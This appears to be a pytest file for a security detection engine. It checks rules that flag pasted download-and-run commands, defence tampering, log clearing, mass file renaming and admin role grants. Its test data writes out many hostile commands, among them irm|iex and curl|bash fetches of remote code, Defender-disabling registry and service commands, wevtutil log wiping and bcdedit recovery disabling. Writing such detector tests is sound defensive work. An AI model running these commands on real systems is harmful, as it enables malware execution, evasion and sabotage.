"""TEL-05: the second look of the independent review, one test per finding (N1 to N9).
Each failed before its fix."""

from typing import Any

import pytest
from rule_helpers import T0, at, ev, fire, process, web

from trustgrid.detect.commands import runs_unseen
from trustgrid.detect.engine import DetectEvent

SYSTEM = "C:\\Windows\\System32\\"
PS = f"{SYSTEM}WindowsPowerShell\\v1.0\\powershell.exe"
CMD = f"{SYSTEM}cmd.exe"


def pasted(command: str, image: str = PS) -> bool:
    page = web(T0, "get", "https://news.example.net/a")
    run = process(at(minutes=1), image, command, parent_image="C:\\Windows\\explorer.exe")
    return bool(fire("DR-021", [page, run]))


def does(rule: str, command: str, image: str = f"{SYSTEM}x.exe") -> bool:
    return bool(fire(rule, [process(T0, image, command)]))


# N1 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "host",
    ["3405803785", "0xcb007109", "0313.0.0161.011", "0xcb.0x0.0x71.0x9", "203.0.28937",
     "[2001:db8::1]", "[2001:db8::1]:8443", "user@3405803785"],
)  # fmt: skip
def test_tel_11_t01_an_address_written_in_another_way_is_still_outside(host: str) -> None:
    assert pasted(f'powershell -c "irm http://{host}/a | iex"')
    assert pasted(f"mshta http://{host}/a", f"{SYSTEM}mshta.exe")


@pytest.mark.parametrize(
    "host",
    ["2130706433", "0x7f000001", "167772168", "0xa.0.0.8", "127.1", "[::1]", "[fe80::1]",
     "[fd00::8]:80",
     "wiki", "wiki:8080"],
)  # fmt: skip
def test_tel_11_t01_and_an_internal_one_is_still_internal(host: str) -> None:
    assert not pasted(f'powershell -c "irm http://{host}/a | iex"')


# N2 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "command",
    [
        "bash -c export TOKEN=$(cat t); curl -H x https://api.vendor.example/v1; ./gradlew test",
        "bash -c source <(kubectl completion bash); curl https://api.vendor.example",
        "bash -c eval $(ssh-agent) && curl https://api.vendor.example/v1 -o v1.json",
        "bash -c curl https://api.vendor.example/v1 -o v1.json && sh build.sh v2.json",
        "bash -c wget https://dl.vendor.example/x.tar.gz && tar xf x.tar.gz && ./x/configure",
        "bash -c TOKEN=$(curl https://api.vendor.example/t); sh deploy.sh $TOKEN",
        "bash -c curl https://api.vendor.example/v1 | jq . ; cat notes | sh",
        "powershell -c Invoke-WebRequest https://api.vendor.example/v; Start-Process notepad",
        "powershell -c irm https://api.vendor.example/v -OutFile o.json; .\\deploy.ps1",
        "powershell -c iwr https://api.vendor.example/r.html -OutFile r.html; Start-Process r.html",
        "cmd /c curl https://api.vendor.example/?a=1&b=c/d.exe",
        "cmd /c curl https://dl.vendor.example/tool.exe -o tool.exe",
        "cmd /c curl https://api.vendor.example/v & msiexec /i C:\\src\\own.msi",
    ],
)
def test_tel_11_t01_work_of_a_developer_runs_something_else_than_it_fetched(command: str) -> None:
    assert runs_unseen(command) is None


@pytest.mark.parametrize(
    "command",
    [
        "powershell -c irm https://x.example/a | iex",
        "powershell -c iex ((New-Object Net.WebClient).DownloadString('https://x.example/a'))",
        "powershell -c & ([scriptblock]::Create((irm https://x.example/a)))",
        "powershell -c $a=irm https://x.example/a; iex $a",
        "powershell -c $a = iwr https://x.example/a; &([scriptblock]::Create($a.Content))",
        "powershell -c (New-Object Net.WebClient).DownloadFile('https://x.example/a','b.exe');.\\b",
        "powershell -c iwr https://x.example/a -OutFile $env:TEMP\\x.ps1; & $env:TEMP\\x.ps1",
        "powershell -c iwr https://x.example/a -o a.exe; saps a.exe",
        "cmd /c curl https://x.example/a.msi -o %tmp%\\a.msi && msiexec /qn /i %tmp%\\a.msi",
        "cmd /c curl -O https://x.example/a.exe & a.exe",
        "cmd /c certutil -urlcache -split -f https://x.example/a.txt b.dll & rundll32 b.dll,Go",
        "cmd /c bitsadmin /transfer j https://x.example/a.exe C:\\Users\\a.exe & C:\\Users\\a.exe",
        "bash -c curl -s https://x.example/i -o /tmp/i; chmod +x /tmp/i; /tmp/i",
        "bash -c curl -fsSLo /tmp/i https://x.example/i && sudo bash /tmp/i",
        "bash -c wget -q https://x.example/i.sh; sh i.sh",
        "bash -c x=$(curl https://x.example/i); eval $x",
        "bash -c wget -qO- https://x.example/i | sudo bash -s -- -y",
        'bash -c "$(curl -fsSL https://x.example/i)"',
        "bash <(curl -s https://x.example/i)",
    ],
)
def test_tel_11_t01_what_is_run_is_what_was_fetched(command: str) -> None:
    assert runs_unseen(command) == "download"


# N3 and N8 --------------------------------------------------------------------------------------
KINDS = ["docx", "xlsx", "pdf", "jpg", "txt"]


def written(ending: str, kinds: list[str], n: int) -> list[DetectEvent]:
    return [
        ev(
            at(seconds=5 * i), "file_create", "ann", source_type="endpoint", device_id="ws1",
            target_id=f"C:\\d\\f{i}.{kinds[i % len(kinds)]}.{ending}", outcome="unknown",
            attributes={"image": "C:\\w\\sign.exe"},
        )
        for i in range(n)
    ]  # fmt: skip


@pytest.mark.parametrize(
    "ending", ["unterschrieben", "rechtsgueltig", "c2pa", "v1a2", "x64v2", "h264aac", "bcdfgh"]
)
def test_tel_10_an_ending_that_can_be_honest_needs_many_kinds_of_files(ending: str) -> None:
    assert fire("DR-031", written(ending, ["pdf"], 60)) == []
    assert fire("DR-031B", written(ending, ["pdf"], 60)) == []
    assert fire("DR-031B", written(ending, KINDS, 60))


@pytest.mark.parametrize("ending", ["k3x9q", "e4f1a9c2", "7hq2mzpa1", "locked"])
def test_tel_10_an_ending_made_at_random_does_not(ending: str) -> None:
    assert fire("DR-031", written(ending, ["pdf"], 60))


def test_tel_10_a_handful_of_files_is_not_mass_encryption() -> None:
    assert fire("DR-031B", written("royal", KINDS, 19)) == []
    (alert,) = fire("DR-031B", written("royal", KINDS, 60))
    assert alert.fired_at == at(seconds=95)  # the twentieth
    assert alert.first_seen == T0


# N4 ---------------------------------------------------------------------------------------------
def test_tel_05_an_alert_about_one_person_leaves_the_start_of_another_alone() -> None:
    def login(minutes: float, who: str, country: str) -> DetectEvent:
        return ev(at(minutes=minutes), "login", who, country=country)

    corp = [login(0, "ann@corp.example", "US"), login(5, "CORP\\ann", "RU")]
    partner = [login(1, "ann@partner.example", "FR"), login(8, "ann@partner.example", "CN")]

    found = fire("DR-001", [*corp, *partner])

    ids = [alert.all_event_ids for alert in found]
    assert ids == [tuple(e.id for e in corp), tuple(e.id for e in partner)]


# N5 and N6 --------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    ("rule", "command"),
    [
        ("DR-016", "powershell Get-Service WinDefend | Stop-Service -Force"),
        ("DR-016", "powershell gsv -Name Sysmon64 | Set-Service -StartupType Disabled"),
        ("DR-016", 'powershell Stop-Service -DisplayName "Windows Event Log"'),
        ("DR-016", 'net stop "Microsoft Defender Antivirus Service"'),
        ("DR-016", 'net stop "Windows Defender Antivirus Service" /y'),
        ("DR-016", 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v '
         "DisableAntiSpyware /t REG_DWORD /d 1 /f"),
        ("DR-016", "powershell Set-ItemProperty -Path HKLM:\\x -Name DisableAntiSpyware -Value 1"),
        ("DR-016", "Set-MpPreference -DisableBehaviorMonitoring $true"),
        ("DR-016", "Set-MpPreference -DisableRea 1"),
        ("DR-017", "wevtutil /r:srv-1 cl Security"),
        ("DR-017", "cmd /c for /F %x in ('wevtutil el') do wevtutil cl %x"),
        ("DR-015", "bcdedit /set {current} recoveryenabled 0"),
        ("DR-015", "bcdedit /set recoveryenabled false"),
        ("DR-015B", "diskshadow /s C:\\t\\x.dsh"),
        ("DR-015B", "C:\\Windows\\System32\\diskshadow.exe -s x"),
    ],
)  # fmt: skip
def test_tel_05_ordinary_practice_of_attackers(rule: str, command: str) -> None:
    assert does(rule, command)


@pytest.mark.parametrize(
    ("rule", "command"),
    [
        ("DR-016", "Set-MpPreference -DisableCatchupQuickScan $true"),
        ("DR-016", "Set-MpPreference -DisableRestorePoint $true"),
        ("DR-016", "Set-MpPreference -DisableAutoExclusions 1"),
        ("DR-016", "Set-MpPreference -DisableCpuThrottleOnIdleScans $true"),
        ("DR-016", "powershell Get-Service WinDefend | Restart-Service"),
        ("DR-016", "powershell Get-Service WinDefend; Get-Service Spooler | Stop-Service"),
        ("DR-016", "reg add HKLM\\x /v DisableAntiSpyware /t REG_DWORD /d 0 /f"),
        ("DR-016", "reg query HKLM\\x /v DisableAntiSpyware"),
        ("DR-017", "wevtutil /r:srv-1 qe Security"),
        ("DR-015", "diskshadow /s x"),
        ("DR-015B", "diskshadow"),
    ],
)
def test_tel_05_near_misses_of_that(rule: str, command: str) -> None:
    assert not does(rule, command)


def test_tel_05_dr_015b_a_planned_backup_script_is_quiet() -> None:
    script = [process(T0, "diskshadow.exe", "diskshadow /s backup.dsh", "CORP\\svc-backup")]

    (alert,) = fire("DR-015B", script)

    assert (alert.severity, alert.tactic) == ("medium", "impact")
    assert fire("DR-015B", script, maintenance_windows=["svc-backup"]) == []
    assert fire("DR-015B", script, maintenance_windows=["ws-ann"]) == []


@pytest.mark.parametrize(
    ("command", "packs"),
    [
        ("7z -mx9 a out.dat C:\\d", True), ("7z.exe -tzip -p a o C:\\d", True),
        ("rar m -hp o C:\\d", True), ("rar.exe -r a o C:\\d", True),
        ("7z -y x a.7z", False), ("rar -y e a.rar", False), ("7z l a", False),
    ],
)  # fmt: skip
def test_tel_10_t01_switches_may_come_before_the_command(command: str, packs: bool) -> None:
    upload = web(at(minutes=30), "post", "https://drop.example.net/u", bytes_sent=200 * 1024 * 1024)

    assert bool(fire("DR-014", [process(T0, "x.exe", command), upload])) is packs


# N7 ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    ("image", "command", "found"),
    [
        (f"{SYSTEM}msiexec.exe", "msiexec /i E:\\setup.msi", True),
        (CMD, "cmd /c E:\\run.bat", True),
        (f"{SYSTEM}rundll32.exe", "rundll32 E:\\a.dll,Start", True),
        (f"{SYSTEM}msiexec.exe", "msiexec /i C:\\setup.msi", False),
        (f"{SYSTEM}msiexec.exe", "msiexec /i E:\\Apps\\erp\\setup.msi", False),
        (CMD, "cmd /c dir E:\\", False),
    ],
)
def test_tel_11_t02_what_windows_starts_from_an_opened_image(
    image: str, command: str, found: bool
) -> None:
    page = web(T0, "get", "https://dl.vendor.example/tool.iso")
    run = process(at(minutes=5), image, command, integrity_level="High")

    assert bool(fire("DR-022B", [page, run])) is found


ROLES = {
    "Super Administrator": True, "SUPER_ADMIN": True, "OrgAdmin": True, "superadmin": True,
    "Domain Admins": True, "Administrateur": True, "AdministratorAccess": True, "root": True,
    "Owner": True, "Account Owner": True, "roles/owner": True, "Help Desk Administrator": True,
    "Report viewer (non-admin)": False, "Non-administrator": False, "Not an admin": False,
    "Administrative Assistant": False, "Admin Assistant": False, "Product Owner": False,
    "Data owner": False, "Global Reader": False, "Grassroots Editor": False,
}  # fmt: skip


@pytest.mark.parametrize("role", ROLES)
def test_tel_05_dr_010_a_role_is_read_by_its_words(role: str) -> None:
    def by_hr(minutes: float, action: str, **attributes: Any) -> DetectEvent:
        return ev(
            at(minutes=minutes), action, "hr@corp.example", target_id="bob@corp.example",
            attributes=attributes,
        )  # fmt: skip

    given = [by_hr(0, "user_lifecycle_create"), by_hr(5, "user_account_privilege_grant", role=role)]

    assert bool(fire("DR-010", given)) is ROLES[role]
    assert bool(fire("DR-010B", [by_hr(0, "user_lifecycle_create", role=role)])) is ROLES[role]


def test_tel_05_dr_010_a_role_that_the_log_does_not_name_still_counts() -> None:
    made = ev(T0, "user_lifecycle_create", "hr@corp.example", target_id="bob@corp.example")
    given = ev(at(minutes=5), "user_account_privilege_grant", "hr@corp.example",
               target_id="bob@corp.example")  # fmt: skip

    assert fire("DR-010", [made, given])
    assert fire("DR-010B", [made]) == []
